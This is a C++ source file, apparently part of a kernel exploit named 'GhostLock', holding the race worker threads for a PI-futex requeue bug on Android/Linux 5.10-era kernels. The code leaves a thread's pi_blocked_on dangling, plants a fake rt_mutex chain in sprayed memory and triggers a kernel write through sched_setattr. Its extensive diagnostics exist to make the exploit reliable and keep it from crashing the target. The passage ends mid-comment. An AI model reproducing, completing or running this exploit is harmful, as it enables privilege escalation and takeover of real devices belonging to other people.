/*
 * GhostLock — PI race worker threads and the per-write route entry.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "race/threads.hpp"

#include "attack/ops.hpp"
#include "attack/write_guard.hpp"
#include "kernel/target.h"
#include "profile/accessors.hpp"
#include "profile/model.h"
#include "route/route_controller.h"
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"
#include "race/trigger_guard.hpp"
#include "race/walk_replay.hpp"
#include "support/trial_log.hpp"

#include <cstring>
#include <fcntl.h>
#include <sys/syscall.h>

using namespace ghostlock;

namespace {
    /* Monotonic clock in ms; -1 if the clock cannot be read. */
    int64_t now_mono_ms(void) {
        struct timespec ts{};
        if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) {
            return -1;
        }
        return static_cast<int64_t>(ts.tv_sec) * 1000LL +
               static_cast<int64_t>(ts.tv_nsec / 1000000L);
    }

    /* Elapsed ms since a race start reference; -1 when the reference is unset. */
    long long elapsed_since_ms(int64_t start_ms) {
        if (start_ms <= 0) {
            return -1;
        }
        const int64_t now = now_mono_ms();
        if (now < 0) {
            return -1;
        }
        return static_cast<long long>(now - start_ms);
    }
} // namespace

namespace ghostlock::race {
    namespace {
        /* pass12 (PR#960 fix 1): shared settle/wait/chain-timeout policy used
         * by run(), the owner thread, the consumer and reset(). One source
         * keeps the ordering check meaningful everywhere: the chain deadline
         * must sit strictly between the post-requeue settle and the waiter
         * timeout, or the requeue races the owner's cleanup. */
        constexpr uint32_t kFastRepairSettleUs = 5000;
        constexpr uint32_t kFastRepairWaitUs = 20000;
        constexpr uint32_t kChainTimeoutFloorUs = 10000;
        constexpr uint32_t kOwnerQueueDeadlineMs = 200;

        uint32_t route_settle_us() noexcept {
            return session::g_exploit_session.race.fast_repair.load()
                       ? kFastRepairSettleUs
                       : session::g_exploit_session.profile.race_setup_settle_us();
        }

        uint32_t route_waiter_timeout_us() noexcept {
            if (session::g_exploit_session.race.fast_repair.load()) {
                return kFastRepairWaitUs;
            }
            constexpr uint64_t kMicrosPerMilli = 1000;
            return static_cast<uint32_t>(
                static_cast<uint64_t>(
                    session::g_exploit_session.profile.race_route_wait_ms()) *
                kMicrosPerMilli);
        }

        /* The owner must still be queued on chain_futex when the requeue runs,
         * and must time out before the waiter's cleanup. Derive the deadline
         * from the race setup settle (not the W1 verification delay), leaving
         * at least one settle interval after the requeue. Returns 0 when the
         * profile's ordering cannot satisfy both constraints. */
        uint32_t chain_timeout_us() noexcept {
            const uint32_t settle_us = route_settle_us();
            const uint32_t waiter_us = route_waiter_timeout_us();
            if (waiter_us == 0) return 0;
            uint64_t chain_us = settle_us != 0
                                    ? static_cast<uint64_t>(settle_us) * 2
                                    : 100000;
            if (chain_us < kChainTimeoutFloorUs) chain_us = kChainTimeoutFloorUs;
            if (waiter_us != 0 &&
                chain_us >= static_cast<uint64_t>(waiter_us)) {
                chain_us = static_cast<uint64_t>(waiter_us) / 2;
            }
            if (chain_us <= settle_us) return 0;
            return static_cast<uint32_t>(chain_us);
        }

        bool read_proc_line(const char *path, char *buffer, size_t capacity) noexcept {
            const int32_t fd = open(path, O_RDONLY | O_CLOEXEC);
            if (fd < 0) return false;
            const ssize_t n = read(fd, buffer, capacity - 1);
            (void) close(fd);
            if (n <= 0) return false;
            buffer[n] = 0;
            return true;
        }

        /* A pre-syscall flag only proves intent. /proc/self/task/<tid>/syscall
         * reports the syscall a blocked task is actually sleeping in, so the
         * main thread can wait for FUTEX_LOCK_PI instead of guessing. Older or
         * restricted kernels may mask it; wchan still names the rt_mutex sleep
         * point there. */
        bool owner_queued_on_chain(int32_t tid) noexcept {
            char path[64];
            char line[256];
            (void) snprintf(path, sizeof(path), "/proc/self/task/%d/syscall", tid);
            if (read_proc_line(path, line, sizeof(line))) {
                if (strncmp(line, "running", 7) != 0) {
                    long syscall_nr = -1;
                    unsigned long op = 0;
                    if (sscanf(line, "%ld %*s %lx", &syscall_nr, &op) == 2) {
                        if (syscall_nr == SYS_futex &&
                            (op & static_cast<unsigned long>(FUTEX_CMD_MASK)) ==
                                static_cast<unsigned long>(FUTEX_LOCK_PI)) {
                            return true;
                        }
                        /* A different syscall means the owner is not parked on
                         * the chain futex yet (or already timed out). */
                        if (syscall_nr >= 0) return false;
                    }
                } else {
                    return false;
                }
            }
            (void) snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", tid);
            if (read_proc_line(path, line, sizeof(line))) {
                if (strstr(line, "rt_mutex") != nullptr ||
                    strstr(line, "futex") != nullptr) {
                    return true;
                }
            }
            /* Some builds hide syscall/wchan. Between storing owner_tid and the
             * chain lock the only blocking point is FUTEX_LOCK_PI, so an
             * uninterruptible/sleeping state is still evidence of queueing. */
            (void) snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
            if (read_proc_line(path, line, sizeof(line))) {
                char *rparen = strrchr(line, ')');
                if (rparen != nullptr && rparen[1] == ' ' &&
                    (rparen[2] == 'S' || rparen[2] == 'D')) {
                    return true;
                }
            }
            return false;
        }

        bool wait_for_owner_chain_queue(const PiRace &race) noexcept {
            struct timespec started{};
            SYSCHK(clock_gettime(CLOCK_MONOTONIC, &started));
            int32_t tid = 0;
            for (;;) {
                if (race.owner_stop.load() || race.owner_chain_done.load()) {
                    return false;
                }
                tid = race.owner_tid.load();
                if (tid > 0) break;
                if (runtime_time::runtime_elapsed_ms(&started) >=
                    static_cast<double>(kOwnerQueueDeadlineMs)) {
                    return false;
                }
                usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
            }
            for (;;) {
                if (race.owner_stop.load() || race.owner_chain_done.load()) {
                    return false;
                }
                if (owner_queued_on_chain(tid)) return true;
                if (runtime_time::runtime_elapsed_ms(&started) >=
                    static_cast<double>(kOwnerQueueDeadlineMs)) {
                    return false;
                }
                usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
            }
        }
    } // namespace

    void *waiter_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        const memory::WriteRequest *request = race->request;
        support::disable_rseq_for_thread();
        int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->waiter_tid.store(tid);
        /* pass6.2 (owner addendum item 6): thread lifecycle events with TID +
         * CPU; futex word snapshots around every lifecycle point. */
        support::trial_thread_event("waiter", "start");
        support::trial_futex_snap("waiter_start", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0) != 0)
            pr_error("waiter lock chain errno=%d\n", errno);
        race->waiter_ready.store(1);
        while (!race->owner_started.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        struct timespec timeout;
        SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
        /* pass12 (PR#960 fix 1): single timeout source shared with the owner's
         * chain-deadline ordering check (route_waiter_timeout_us()). */
        const uint64_t wait_ns =
                static_cast<uint64_t>(route_waiter_timeout_us()) * 1000ULL;
        timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
        timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
        if (timeout.tv_nsec >= 1000000000L) {
            timeout.tv_sec++;
            timeout.tv_nsec -= 1000000000L;
        }
        /* pass6.2: park/woke events + word snapshots. The park event and the
         * snapshot land before waiter_waiting.store(1): no durable I/O may
         * fall inside the arm -> futex-entry window (the requeue race). */
        support::trial_futex_snap("waiter_before_park", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        support::trial_thread_event("waiter", "park");
        race->waiter_waiting.store(1);
        errno = 0;
        (void) support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0,
                                 &timeout, &race->target_futex, 0);
        support::trial_thread_event("waiter", "woke");
        support::trial_futex_snap("waiter_after_park", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        route::RouteController controller;
        controller.init(race, &session::g_exploit_session.profile);
        race->route_status = controller.execute(request);
        if (controller.fallback_used) {
            pr_warning("TCP route cleanly failed; used Select Stack fallback\n");
        }
        if (route::route_needs_ghost_disarm(session::g_exploit_session.profile)) {
            /* remove_waiter() left this thread's pi_blocked_on pointing at the
         * reclaimed stack waiter. Force one final slow-path removal while the
         * stack frame is still alive, matching the 5.x multicast primitive's
         * disarm step. Without this, thread exit leaves a walkable dangling
         * ghost and the next mm_struct spray can panic the kernel. */
            uint32_t dummy_pi = 0x80000000U | static_cast<uint32_t>(getpid());
            struct timespec expired = {.tv_sec = 0, .tv_nsec = 0};
            errno = 0;
            long disarm = support::futex_op(&dummy_pi, FUTEX_LOCK_PI, 0, &expired, nullptr, 0);
            pr_info("mcast ghost disarm ret=%ld errno=%d\n", disarm, errno);
        }
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        while (!race->owner_chain_done.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        support::trial_thread_event("waiter", "exit");
        return nullptr;
    }

    void *owner_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        support::trial_thread_event("owner", "start");
        support::trial_futex_snap("owner_start", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        /* pass6.8 (DIAGNOSIS13 §3): owner timeline - the timestamps that prove
         * owner_chain_done is not a chain-settled signal (it is set AFTER
         * route_done, i.e. after every healthy arm window). */
        pr_info("owner start t=%lldus\n", support::trial_now_us());
        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\n", errno);
        while (!race->waiter_ready.load() &&
               !race->owner_stop.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (race->owner_stop.load()) {
            if (lock_target == 0)
                support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
            return nullptr;
        }
        race->owner_started.store(1);
        /* Original chain design (pass12 note): the owner holds target_futex,
         * the waiter parks with FUTEX_WAIT_REQUEUE_PI and the requeue fails
         * with EAGAIN; the waiter's own timeout then wakes it and it runs the
         * route. Owner takes chain_futex BEFORE the requeue, matching the
         * upstream route: chain_futex is owned by the waiter thread, so the
         * requeue's chain walk reports -EDEADLK and its error path calls
         * remove_waiter in the cmp_requeue caller's context. That call clears
         * current's (not the proxied task's) pi_blocked_on - the unpatched
         * shape that leaves the waiter's pi_blocked_on dangling at its stack
         * waiter, which the trigger walk needs. The main thread waits for this
         * task to actually enter FUTEX_LOCK_PI (see wait_for_owner_chain_queue)
         * before it requeues. */
        const int32_t owner_tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->owner_tid.store(owner_tid);
        {
            /* pass12 (PR#960 fix 1 core finding): the chain deadline is an
             * ABSOLUTE CLOCK_REALTIME timespec. On the target 5.10 kernel a
             * monotonic-derived deadline was interpreted as already past and
             * silently prevented the PI cycle, so the owner never queued. */
            struct timespec ct;
            SYSCHK(clock_gettime(CLOCK_REALTIME, &ct));
            long chain_ns = static_cast<long>(chain_timeout_us()) * 1000L;
            if (chain_ns <= 0) {
                pr_error("owner chain timeout ordering invalid\n");
                chain_ns = static_cast<long>(kChainTimeoutFloorUs) * 1000L;
            }
            ct.tv_nsec += chain_ns;
            if (ct.tv_nsec >= 1000000000L) {
                ct.tv_sec += ct.tv_nsec / 1000000000L;
                ct.tv_nsec %= 1000000000L;
            }
            errno = 0;
            long cr = support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, &ct,
                                        nullptr, 0);
            pr_info("owner chain timed lock ret=%ld errno=%d\n", cr, errno);
        }
        /* pass12 (PR#960 fix 1): release target IMMEDIATELY after the chain
         * attempt - before the waiter's timeout cleanup runs.
         * rt_mutex_cleanup_proxy_lock() then takes the lock itself and skips
         * remove_waiter(), leaving the stale pi_blocked_on in place for the
         * trigger walk. */
        if (lock_target == 0) {
            errno = 0;
            (void) support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0,
                                     nullptr, nullptr, 0);
            /* No exit-time unlock reads lock_target anymore (see below), so
             * the PR's lock_target = -1 sentinel would be a dead store. */
        }
        race->owner_chain_done.store(1);
        /* pass6.8 (DIAGNOSIS13 §3): owner timeline points + the requeue ->
         * owner_chain_done delta. route_done_at_store=1 (the waiter releases
         * chain_futex only AFTER route_done) proves the store lands AFTER every
         * healthy arm window - the pass6.7 gate was inverted. */
        {
            const long long t_acq = support::trial_now_us();
            const long long rq = race->requeue_issued_us.load();
            const long long delta = rq > 0 ? t_acq - rq : -1;
            pr_info("owner chain_acquired t=%lldus\n", t_acq);
            pr_info("owner chain_done store t=%lldus requeue_to_done_us=%lld "
                    "route_done_at_store=%d\n",
                    t_acq, delta, race->route_done.load());
        }
        /* pass6.2: after the chain lock is held (the store->lock window above
         * stays free of durable I/O - the requeue precondition). */
        support::trial_thread_event("owner", "chain_acquired");
        support::trial_futex_snap("owner_chain_acquired", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        while (!race->owner_stop.load()) sleep(1);
        /* pass12 (PR#960 fix 1): target_futex was released immediately after
         * the chain attempt above, so no exit-time unlock remains (the
         * GL_KEEP_LOCK debug gate that guarded it goes with it; the backend
         * unwind override is untouched). The chain_futex release below stays:
         * it is the pass5 dead-owner-word fix and is unconditional. */
        /* pass6, crash #11: release chain_futex before exiting. The waiter's
         * FUTEX_UNLOCK_PI hands chain_futex to this thread via PI handoff, and
         * a thread exiting while holding a PI futex leaves a dead-owner word
         * (observed 0x80005F7F after the pass5 trial) that nobody can clear:
         * a non-owner FUTEX_UNLOCK_PI returns EPERM (observed errno=1 in the
         * pass5 unwind). GL_KEEP_LOCK only ever gated target_futex, so this
         * release is unconditional (even under GL_KEEP_LOCK) and the pass5
         * unwind stays a pure VERIFIER (expect before=0 clean=1). */
        errno = 0;
        long chain_release = support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI,
                                               0, nullptr, nullptr, 0);
        pr_info("owner chain_futex release ret=%ld errno=%d\n", chain_release,
                errno);
        support::trial_thread_event("owner", "exit");
        support::trial_futex_snap("owner_exit", &race->wait_futex,
                                  &race->target_futex, &race->chain_futex);
        return nullptr;
    }

    /* Render a cpuset as a compact "0,2,5" string for the pin diagnostics. */
    static void consumer_cpu_mask_string(const cpu_set_t &set, char *out, size_t out_size) {
        size_t off = 0;
        const long online = sysconf(_SC_NPROCESSORS_ONLN);
        const int32_t n = (online > 0 && online < CPU_SETSIZE)
                              ? static_cast<int32_t>(online)
                              : CPU_SETSIZE;
        for (int32_t i = 0; i < n && off + 5 < out_size; i++) {
            if (CPU_ISSET(i, &set)) {
                off += static_cast<size_t>(
                    snprintf(out + off, out_size - off, "%s%d", off ? "," : "", i));
            }
        }
        if (off == 0) snprintf(out, out_size, "none");
    }

    void *consumer_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        /* The profile's recommended consumer core, overridable via GL_CONSUMER_CPU
         * for field testing (the profile value stays authoritative otherwise). */
        int32_t pin_cpu = race->consumer_cpu;
        if (const char *ovr = getenv("GL_CONSUMER_CPU")) {
            const int32_t v = atoi(ovr);
            if (v >= 0 && v < CPU_SETSIZE) pin_cpu = v;
        }
        /* sched_setaffinity() updates the allowed mask but does not force an
         * immediate migration, so a sched_getcpu() right after the pin reports
         * the core the scheduler placed the thread on (possibly a big core),
         * not the pinned one. Verify the mask took, retry once, then yield so
         * the thread is actually on the pinned core before the race window. */
        cpu_set_t allowed{};
        bool pinned = false;
        int32_t pin_error = 0;
        for (int32_t attempt = 0; attempt < 2; attempt++) {
            /* pass12 (PR#960 fix 1): a rejected affinity stops the race dirty
             * instead of silently co-locating the workers. */
            pinned = kernel::pin_to_core(static_cast<size_t>(pin_cpu));
            if (!pinned) pin_error = errno;
            if (sched_getaffinity(0, sizeof(allowed), &allowed) == 0 &&
                CPU_ISSET(pin_cpu, &allowed)) break;
            sched_yield();
        }
        if (!pinned) {
            support::fail_stop_dirty_race("consumer cpu affinity", pin_error);
        }
        sched_yield();
        char mask[128];
        consumer_cpu_mask_string(allowed, mask, sizeof(mask));
        pr_info("consumer thread running on cpu=%d (pinned=%d allowed=%s)\n",
                sched_getcpu(), pin_cpu, mask);
        /* pass6.2: lifecycle event (the pin confirmation above already carries
         * the CPU; the event carries the TID). */
        support::trial_thread_event("consumer", "start");
        /* pass6.3 R3: the trigger guard is fail-closed; GL_TRIGGER_GUARD=0
         * disables it (owner-approved experiments only). */
        bool guard_enabled = true;
        if (const char *ovr = getenv("GL_TRIGGER_GUARD")) {
            if (ovr[0] == '0') guard_enabled = false;
        }
        if (!guard_enabled) {
            pr_warning("TRIGGER-GUARD disabled by GL_TRIGGER_GUARD=0\n");
        }
        int32_t seen = 0;
        while (!race->consumer_stop.load()) {
            int32_t seq = race->consumer_go.load();
            if (seq == 0 || seq == seen) {
                __asm__ volatile (


                "yield"
                ::: "memory");
                continue;
            }
            seen = seq;
            int32_t tid = race->waiter_tid.load();
            int32_t calls_this_seq = 0;
            while (!race->consumer_stop.load() &&
                   race->consumer_go.load() == seq) {
                uint32_t delay_usec = race->route_delay_usec.load();
                if (delay_usec > 0) usleep(static_cast<useconds_t>(delay_usec));
                for (uint32_t burst = 0;
                     burst < session::g_exploit_session.profile.select_consumer_burst_calls(); burst++) {
                    if (race->consumer_stop.load() ||
                        race->consumer_go.load() != seq)
                        break;
                    race->consumer_calls.fetch_add(1);
                    /* pass6.8 (DIAGNOSIS13 §3): monotonic per-run arm id so a
                     * multi-attempt trace is unambiguous (arm-decision / fire /
                     * outcome lines all carry it). */
                    const int32_t arm_id = race->arm_id.fetch_add(1) + 1;
                    race->consumer_inflight.store(1);
                    errno = 0;
                    /* rotate the nice every call; (calls%19)+1 is what makes
                 * sched_setattr succeed on 6.1 compact */
                    int32_t consumer_nice = session::g_exploit_session.profile.has_compact_waiter()
                                            ? (calls_this_seq % 19) + 1
                                            : kernel::PSELECT_CONSUMER_NICE;
                    /* Trigger = the nice change alone. sched_setattr on the
                     * waiter tid walks its pi_blocked_on chain; when that
                     * dangles at the poisoned stack waiter (the cmp_requeue
                     * EDEADLK left it), the walk erases through the fake lock
                     * and performs the write. A futex op here would race the
                     * dangling state with its own PI processing, so none. */
                    /* Trigger snapshot, key=value: the last userspace state a
                     * panicking kernel takes with it (pr_info persists and
                     * fsyncs the trace log). Logged before the call so it
                     * survives the panic this call can cause. */
                    /* pass6.3 R3/R4: fail-closed trigger guard + one
                     * CHAINSTATE line per armed attempt. Firing into a
                     * degraded chain panicked the kernel (DIAGNOSIS8): abort
                     * instead, end this seq (consumer_go=0) and let the
                     * existing counters degrade the attempt to Retryable so
                     * the stage retry re-arms cleanly. */
                    /* pass6.7 R1-R3 (DIAGNOSIS12 §5): the arm-side mitigation
                     * for the H1 class. The deposit age bounds the recycling
                     * window, the requeue state must be settled, and one
                     * armed walk per slot is the tightest arm window. */
                    const long long t_guard = support::trial_now_us();
                    const TriggerGuardState guard_state{
                        race->waiter_waiting.load(),
                        race->route_done.load(),
                        race->requeue_errno.load(),
                        race->requeue_ret.load(),
                        race->armed_target_word.load(),
                        race->armed_chain_word.load(),
                        __atomic_load_n(&race->target_futex, __ATOMIC_RELAXED),
                        __atomic_load_n(&race->chain_futex, __ATOMIC_RELAXED),
                        __atomic_load_n(&race->wait_futex, __ATOMIC_RELAXED),
                        race->owner_chain_done.load(),
                        race->consumer_inflight.load(),
                        guard_enabled,
                        t_guard - race->armed_deposit_us.load(),
                        calls_this_seq > 0 ? 1 : 0,
                    };
                    const TriggerGuardVerdict verdict =
                            trigger_guard_check(guard_state);
                    char guard_token[64];
                    if (verdict.ok) {
                        snprintf(guard_token, sizeof(guard_token), "%s",
                                 verdict.bypassed ? "bypass" : "pass");
                    } else {
                        snprintf(guard_token, sizeof(guard_token), "abort:%s",
                                 verdict.reason);
                    }
                    /* pass6.8 (DIAGNOSIS13 §3): the arm-decision table - ONE
                     * line = the whole decision (each precondition PASS/FAIL +
                     * the REFUTED owner_chain_done gate + the verdict). Logged
                     * at arm-decision time (before the critical section), so a
                     * direct flush is contract-safe. Replaces the old bare
                     * reason= abort as the decision record. */
                    {
                        char decision[512];
                        const std::size_t dn = trigger_guard_decision_line(
                                decision, sizeof(decision), arm_id, seq,
                                guard_state);
                        if (dn > 0) pr_info("%s", decision);
                    }
                    if (calls_this_seq == 0) {
                        /* pass6.4 R1: expect=/cur= fields make word drift
                         * forensic-only (it no longer aborts). */
                        char chainstate[256];
                        const std::size_t n = trigger_chainstate_line(
                                chainstate, sizeof(chainstate), seq,
                                guard_state, guard_token);
                        if (n > 0) pr_info("%s", chainstate);
                    }
                    /* pass8 (DIAGNOSIS20): the eager +0x38 readability stamp -
                     * the planted node's lock word (the rtmutex.c:537/:579 +
                     * top_waiter BUG_ON load; trial-74 fault class) and the
                     * owned extent it must land in. Emitted at arm-decision
                     * time, BEFORE the pass6.6 critical-section marker, so
                     * gl_log's fsynced trace
                     * fd + O_SYNC trial log make the line durable even if this
                     * attempt's fire panics the kernel (the same decision-time
                     * flush contract as the decision/CHAINSTATE lines above).
                     * Pure memory reads only; the fire DECISION stays with the
                     * in-critical-section walk_gate, which enforces the same
                     * contract over the fresh re-read words. */
                    {
                        const uintptr_t d20_sbase =
                                session::g_exploit_session.heap.current.base;
                        const long long d20_delta =
                                static_cast<long long>(
                                    session::g_exploit_session.heap.current
                                            .fake_w0 - d20_sbase) -
                                static_cast<long long>(kernel::W0_OFF);
                        const uintptr_t d20_node =
                                race->armed_lock_node.load() != 0
                                        ? race->armed_lock_node.load()
                                        : session::g_exploit_session.heap
                                                  .current.fake_w0;
                        std::uint64_t d20_plus38 = 0;
                        const unsigned char *d20_pb =
                                session::g_exploit_session.heap.skb_buffer.get();
                        if (d20_pb != nullptr) {
                            const std::size_t d20_off =
                                    memory::rt_mutex_plant_buf_off(
                                            d20_node, d20_sbase, d20_delta);
                            if (d20_off + memory::kRtMutexWaiterNodeBytes <=
                                attack::kPayloadChunkSize) {
                                std::memcpy(&d20_plus38,
                                        d20_pb + d20_off + walkreplay::kWLock,
                                        sizeof(d20_plus38));
                            }
                        }
                        const walkreplay::Plus38Readability d20_r =
                                walkreplay::plus38_readability(
                                        d20_plus38, d20_sbase,
                                        d20_sbase + attack::kPayloadChunkSize);
                        char d20line[256];
                        (void) snprintf(
                                d20line, sizeof(d20line),
                                "DIAGNOSIS20 entry=sched_setattr arm_id=%d "
                                "attempt=%d node=%016llx plus38=%016llx "
                                "owned=[%016llx,%016llx) verdict=%s",
                                arm_id, seq,
                                (unsigned long long) d20_node,
                                (unsigned long long) d20_plus38,
                                (unsigned long long) d20_sbase,
                                (unsigned long long) d20_sbase +
                                    (unsigned long long)
                                        attack::kPayloadChunkSize,
                                d20_r.ok ? "ok" : "unreadable");
                        pr_info("%s\n", d20line);
                    }
                    /* pass10 (DIAGNOSIS22): the task-side containment verdict -
                     * evaluated EAGERLY together with the DIAGNOSIS21 stamp
                     * below (same fsynced moment, before the critical section)
                     * and joined to the fire condition further down. Trial 76:
                     * the page side was perfect (hops=1 verdict=ok) yet the
                     * walk died inside the syscall - the faulting word came
                     * from a kernel-task pi field (rt_mutex_adjust_pi's
                     * pi_blocked_on -> waiter->lock deref), which the
                     * page-window reader cannot represent. Dormant while
                     * kTaskSideReaderAvailable==false (verified=false =>
                     * task=unverified stamp token, never vetoes - the
                     * no-reader stall class is deliberately not reproduced;
                     * see walk_replay.hpp's pass-10 layer + DIAGNOSIS22 §3). */
                    bool task_gate_ok = true;
                    const char *task_gate_field = nullptr;
                    /* pass9 (DIAGNOSIS21): the eager FULL-CHAIN containment
                     * stamp - trial 75 proved the single-hop +0x38 contract
                     * insufficient (both DIAGNOSIS20 lines verdict=ok, the
                     * walk still died deeper at an x8=0x5dd7376720-class
                     * garbage base). Simulates rt_mutex_adjust_prio_chain over
                     * the planted structure with the kernel's own offsets and
                     * validates EVERY link value against the owned extent
                     * before the fire. Emitted at arm-decision time, BEFORE
                     * the pass6.6 critical-section marker, through the same
                     * fsynced trace path as DIAGNOSIS20, so the line is durable
                     * even if this attempt's fire panics the kernel. Pure
                     * memory reads only; the FIRE veto stays in the
                     * critical-section chain gate below, which enforces the
                     * same contract over the fresh re-read words. */
                    {
                        const uintptr_t d21_sbase =
                                session::g_exploit_session.heap.current.base;
                        const long long d21_delta =
                                static_cast<long long>(
                                    session::g_exploit_session.heap.current
                                            .fake_w0 - d21_sbase) -
                                static_cast<long long>(kernel::W0_OFF);
                        const uintptr_t d21_lock_armed =
                                race->armed_lock_slot.load();
                        const uintptr_t d21_lock =
                                d21_lock_armed != 0
                                        ? d21_lock_armed
                                        : session::g_exploit_session.heap
                                                  .current.fake_lock;
                        walkreplay::FullChainVerdict d21_v{};
                        d21_v.owned_lo = d21_sbase;
                        d21_v.owned_hi =
                                d21_sbase + attack::kPayloadChunkSize;
                        const unsigned char *d21_pb =
                                session::g_exploit_session.heap.skb_buffer.get();
                        if (d21_pb == nullptr) {
                            d21_v.ok = false;
                            d21_v.fail.field = "chunk";
                        } else {
                            const auto d21_rd = [&d21_pb, d21_sbase,
                                                d21_delta](std::uint64_t va,
                                                          std::size_t off,
                                                          std::uint64_t &out) {
                                /* Range-check BEFORE the mask-based offset map:
                                 * a foreign VA must fail closed, not alias onto
                                 * our page bytes. */
                                if (va < d21_sbase ||
                                    va >= d21_sbase +
                                                 attack::kPayloadChunkSize)
                                    return false;
                                const std::size_t o =
                                        memory::rt_mutex_plant_buf_off(
                                            va, d21_sbase, d21_delta) +
                                        off;
                                if (o + sizeof(out) >
                                    attack::kPayloadChunkSize)
                                    return false;
                                std::memcpy(&out, d21_pb + o, sizeof(out));
                                return true;
                            };
                            d21_v = walkreplay::full_chain_gate(
                                    d21_lock, d21_rd, d21_v.owned_lo,
                                    d21_v.owned_hi);
                        }
                        /* pass10 (DIAGNOSIS22): task-side subjects - the
                         * WAKETASK victim identity is slide_init_task() (the
                         * same value the WAKETASK stamp records and the plant
                         * spec carries as task_va); the churn task's
                         * task_struct VA has no pre-fire userspace source, so
                         * its subject is skipped (identity 0). Offsets come
                         * from the profile-driven getters (runtime authority;
                         * fallbacks = the pinned android12-5.10 layout cited
                         * in walk_replay.hpp). */
                        const walkreplay::TaskSideVerdict d21_ts =
                                walkreplay::evaluate_task_side(
                                        static_cast<std::uintptr_t>(
                                                ghostlock::profile::
                                                        slide_init_task()),
                                        0, d21_v.owned_lo, d21_v.owned_hi,
                                        walkreplay::TaskSideOffsets{
                                                ghostlock::profile::
                                                        fake_task_pi_lock_off(),
                                                ghostlock::profile::
                                                        fake_task_pi_waiters_off(),
                                                ghostlock::profile::
                                                        fake_task_pi_blocked_on_off()});
                        if (d21_ts.verified && !d21_ts.ok) {
                            task_gate_ok = false;
                            task_gate_field = d21_ts.fail.field;
                        }
                        char d21line[256];
                        walkreplay::full_chain_stamp_line(
                                d21line, sizeof(d21line), "sched_setattr",
                                d21_v, d21_v.owned_lo, d21_v.owned_hi,
                                &d21_ts);
                        pr_info("%s\n", d21line);
                    }
                    if (!verdict.ok) {
                        /* pass6.8 (DIAGNOSIS13 §3): the decision line above is
                         * the full record; this compact tag preserves the
                         * greppable token + attempt/arm_id correlation (the old
                         * multi-field reason= abort is replaced). */
                        pr_warning("TRIGGER-GUARD ABORT arm_id=%d attempt=%d "
                                   "reason=%s\n",
                                   arm_id, seq, verdict.reason);
                        race->consumer_go.store(0);
                        race->consumer_inflight.store(0);
                        break;
                    }
                    /* pass6.6 atomic arm (DIAGNOSIS11 §4): from the final
                     * integrity re-read to the sched_setattr syscall there is
                     * NO syscall - only pure memory and vDSO clock_gettime.
                     * The trigger stamp is buffered and flushed after the
                     * trigger, so the unmonitored deposit->trigger window
                     * shrinks to the re-read->arm delta. */
                    /* [CRITICAL-BEGIN] pass6.6: the host test asserts this
                     * region contains no I/O call. */
                    const long long t_reread = support::trial_now_us();
                    const uintptr_t plant_sbase =
                            session::g_exploit_session.heap.current.base;
                    const long long plant_delta =
                            static_cast<long long>(
                                    session::g_exploit_session.heap.current
                                            .fake_w0 - plant_sbase) -
                            static_cast<long long>(kernel::W0_OFF);
                    const uintptr_t plant_lock =
                            race->armed_lock_slot.load();
                    const uintptr_t plant_node =
                            race->armed_lock_node.load();
                    const memory::RtMutexPlantSpec plant_spec{
                            plant_sbase, plant_lock, plant_node,
                            plant_node != 0
                                    ? plant_node
                                    : session::g_exploit_session.heap.current
                                              .fake_w0,
                            static_cast<uintptr_t>(
                                    ghostlock::profile::slide_init_task()),
                            memory::kRtMutexSentinelPrio,
                            plant_delta};
                    memory::RtMutexPlantCheck plant_chk{0, "ok", true};
                    /* pass6.7 (DIAGNOSIS12 §6): the divergence inventory is
                     * collected inside the critical section (pure memory) and
                     * flushed after it - zero I/O stays zero. */
                    memory::RtMutexPlantDiff diffs[8];
                    std::size_t diff_n = 0;
                    {
                        const unsigned char *pb =
                                session::g_exploit_session.heap.skb_buffer
                                        .get();
                        if (pb == nullptr) {
                            plant_chk = {0, "chunk", false};
                        } else {
                            for (std::size_t c = 0; c < attack::kPayloadChunks;
                                 c++) {
                                const std::span<const std::byte> chunk{
                                        reinterpret_cast<const std::byte *>(
                                                pb) +
                                                c * attack::kPayloadChunkSize,
                                        attack::kPayloadChunkSize};
                                plant_chk =
                                        memory::check_rt_mutex_plant(chunk,
                                                                     plant_spec);
                                if (!plant_chk.ok) {
                                    diff_n = memory::rt_mutex_plant_diffs(
                                            chunk, plant_spec, diffs,
                                            sizeof diffs / sizeof diffs[0]);
                                    break;
                                }
                            }
                        }
                    }
                    /* pass6.8 (DIAGNOSIS13 §3): page-liveness snapshot at the
                     * re-read - the on-device substitute for the kernel-read we
